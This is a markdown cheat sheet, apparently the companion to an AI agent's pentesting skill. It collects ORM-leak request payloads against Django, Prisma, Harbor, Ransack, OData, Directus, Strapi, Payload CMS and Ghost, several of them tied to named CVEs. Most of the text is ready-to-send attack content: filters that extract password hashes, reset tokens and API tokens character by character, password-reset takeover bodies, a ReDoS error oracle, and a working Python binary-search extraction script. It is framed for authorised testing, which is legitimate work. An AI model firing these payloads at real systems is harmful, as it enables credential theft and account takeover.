# ORM Leak — Request Arsenal

Companion to [SKILL.md](SKILL.md). Authorized testing only. Leak prefixes of test-account secrets or canaries; stop at proof.

## 1. Probing field control (any ORM)

```text
?id__gt=0                         # Django
?ordering=password                # Django ordering on a hidden field (sort oracle)
?filter[id][gt]=0                 # Prisma / qs
?q=id=1                           # Beego
?q[id_gt]=0                       # Ransack
?$filter=Id gt 0                  # OData
?filter[id][_gt]=0                # Directus
?filters[id][$gt]=0               # Strapi
?where[id][greater_than]=0        # Payload CMS
```

## 2. Django / DRF

```text
created_by__user__password__startswith=pbkdf2_sha256$
created_by__user__password__contains=abc
created_by__user__email__endswith=@internal.example
created_by__departments__employees__user__password__startswith=p
created_by__departments__employees__departments__employees__user__password__startswith=p   # loop-back for more users
created_by__user__groups__user__password__startswith=p
created_by__user__user_permissions__user__password__startswith=p
categories__articles__id=7                              # second join: escapes is_secret=False precondition
created_by__user__password__regex=^pbkdf2_sha256\$600000\$a       # case-sensitive (SQLite)
created_by__user__password__regex=^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$   # MySQL ReDoS error oracle (500 on match)
```

JSON body form (`filter(**request.data)`):

```json
{"created_by__user__password__startswith": "pbkdf2_sha256$600000$"}
```

Ordering oracle (when only `ordering=` is user-controlled): sort by the hidden field and observe where your own record lands relative to a known record.

## 3. Prisma

```text
GET /articles?filter[createdBy][resetToken][startsWith]=06
GET /articles?filter[createdBy][departments][some][employees][some][resetToken][startsWith]=0
POST /reset  resetToken[not]=E&password=NewTestPass1!
Cookie: resetToken=j:{"not": "E"}
```

```json
{"resetToken": {"not": "E"}, "password": "NewTestPass1!"}
{"resetToken": {"contains": "a"}, "password": "NewTestPass1!"}
{"query": {"createdBy": {"resetToken": {"startsWith": "0"}}}}
```

Time-based (plormber README example):

```bash
plormber prisma-contains \
    --chars '0123456789abcdef' \
    --base-query-json '{"query": {PAYLOAD}}' \
    --leak-query-json '{"createdBy": {"resetToken": {"startsWith": "{ORM_LEAK}"}}}' \
    --contains-payload-json '{"body": {"contains": "{RANDOM_STRING}"}}' \
    --verbose-stats \
    https://target.example/articles/time-based
```

## 4. Beego / Harbor (CVE-2025-30086)

```text
GET /api/v2.0/users?q=email=~example.com          # ~ = fuzzy (icontains)
GET /api/v2.0/users?q=password=~a                 # pre-2.12.4 / 2.13.1
GET /api/v2.0/users?q=salt=~a
GET /api/v2.0/users?q=email__password__startswith=a   # parseExprs overwrite (deny-list bypass)
```

Same `q` parser is used across Harbor list endpoints; test each one you can reach.

## 5. Ransack

```text
?q[user_reset_password_token_start]=0
?q[user_encrypted_password_start]=$2a$
?q[creator_roles_name_cont]=admin&q[creator_recoveries_key_start]=0
?q[user_api_keys_token_start]=a
?q[nonexistent_chain_start]=x          # silently ignored -> compare with real chains to map schema
```

## 6. OData / Entity Framework

```text
?$expand=CreatedBy
?$expand=CreatedBy($select=*)
?$filter=startswith(CreatedBy/PasswordHash,'AQAAAA')
?$filter=contains(CreatedBy/ApiToken,'ab')
?$filter=CreatedBy/ApiToken gt 'm'                 # binary search when functions are disabled
?$filter=CreatedBy/ApiToken ge 'ma' and CreatedBy/ApiToken lt 'mb'
?$orderby=CreatedBy/ApiToken                        # ordering oracle
```

## 7. Directus, Strapi, Payload, Ghost

```text
# Directus < 11.13.0 (CVE-2025-64748): search reaches concealed fields
GET /users?search=<prefix>
GET /users?filter[token][_starts_with]=a
# Strapi (CVE-2023-22894 class)
GET /admin/users?filters[resetPasswordToken][$startsWith]=a
GET /api/articles?filters[createdBy][password][$startsWith]=$2a$
# Payload CMS < 1.7.0 (CVE-2023-30843)
GET /api/users?where[hiddenField][like]=a
# Ghost < 5.46.1 (CVE-2023-31133)
GET /ghost/api/content/posts/?filter=authors.password:~'$2a'
```

Check the exact filter syntax against the product's own API docs for the deployed version before sending; these lines show the shape, not a guaranteed path.

## 8. Comparison-oracle binary search (sketch)

```python
# Leak a value v using only "field > candidate" (OData gt, Django __gt, Ransack _gt).
# Collation order matters: build the alphabet in the database's sort order.
import requests
ALPHA = sorted("0123456789abcdefghijklmnopqrstuvwxyz")   # replace with collation order
def gt(prefix):
    r = requests.get("https://target.example/odata/Articles",
                     params={"$filter": f"CreatedBy/ApiToken gt '{prefix}' and Id eq 7"})
    return len(r.json()["value"]) == 1
known = ""
for _ in range(8):                      # stop at a short prefix for the PoC
    lo, hi = 0, len(ALPHA) - 1
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if gt(known + ALPHA[mid]): lo = mid
        else: hi = mid - 1
    known += ALPHA[lo]
    print(known)
```

`gt(known + c)` is true for every `c` sorting before the next real character, so the search returns the largest such `c`, which equals the next character when the value is longer than the prefix. Validate the last character with an equality check.

## 9. Source review (semgrep)

```bash
git clone https://github.com/elttam/semgrep-rules.git
semgrep --config semgrep-rules/rules ./app
semgrep --config semgrep-rules/rules-audit ./app     # entry points and interesting sinks
grep -rnE 'filter\(\*\*|exclude\(\*\*|\.get\(\*\*|order_by\(\*' ./app    # Django kwargs expansion
grep -rnE 'where:\s*req\.(query|body)' ./app                              # Prisma
```

## Sources

- elttam 2025-12-18, 2024-06-23, 2024-07-08; Positive Security 2023-01-26; plormber README; elttam semgrep-rules README; NVD records (links in SKILL.md).
